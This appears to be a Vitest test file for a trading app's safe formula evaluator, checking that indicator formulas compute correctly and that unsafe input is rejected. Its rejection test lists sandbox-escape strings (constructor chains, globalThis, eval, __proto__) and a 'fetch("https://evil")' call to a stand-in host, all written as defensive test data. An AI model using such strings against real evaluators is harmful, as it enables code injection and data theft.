import { describe, expect, it } from 'vitest';
import { evalFormula, parseFormula } from '../src/indicators/formula';
import { compileCustom } from '../src/indicators/custom';

const ta = {
  sub: (a: number[], b: number[]) => a.map((x, i) => x - b[i]),
  sma: (a: number[], n: number) => a.map((_, i) => (i + 1 < n ? NaN : a.slice(i + 1 - n, i + 1).reduce((s, x) => s + x, 0) / n)),
};

describe('JSON indicator formulas (safe evaluator)', () => {
  const vars = ['high', 'low', 'close', 'len'];
  const env = { high: [3, 5, 7], low: [1, 2, 3], close: [2, 4, 6], len: 2 };
  const run = (f: string) => evalFormula(parseFormula(f, vars), env, ta);

  it('evaluates ta calls, arithmetic, indexing, length and the ternary', () => {
    expect(run('ta.sma(ta.sub(high, low), len)')).toEqual([NaN, 2.5, 3.5]);
    expect(run('(close[2] - low[0]) * 2 + -1')).toBe(9);
    expect(run('close.length > 2 ? 1 : 0')).toBe(1);
    expect(run('[len, 3]')).toEqual([2, 3]);
  });

  it('refuses anything that could run code or reach globals', () => {
    for (const bad of [
      'constructor',
      'close.constructor',
      'ta.sma.constructor("return 1")()',
      'ta["sma"]',
      'window.trademaxDesktop',
      'globalThis',
      'close.map(x => x)',
      'ta.sub(high, low).constructor',
      '(() => 1)()',
      'close = 1',
      'eval("1")',
    ])
      expect(() => run(bad), bad).toThrow();
    expect(() => run('ta.toString()')).toThrow(/not a function/);
    expect(() => run('ta.__proto__()')).toThrow(/not a function/);
  });

  it('compiles a JSON custom indicator end to end without new Function', async () => {
    const def = JSON.stringify({ id: 'rng', name: 'Range', inputs: [{ key: 'len', type: 'int', default: 2 }], outputs: [{ key: 'range', type: 'line', formula: 'ta.sub(high, low)' }] });
    const r = await compileCustom(def, 'json');
    expect(r.errors).toEqual([]);
    const bad = await compileCustom(JSON.stringify({ id: 'x', name: 'X', outputs: [{ key: 'o', formula: 'fetch("https://evil")' }] }), 'json');
    expect(bad.errors.join(' ')).toMatch(/does not parse/);
  });
});
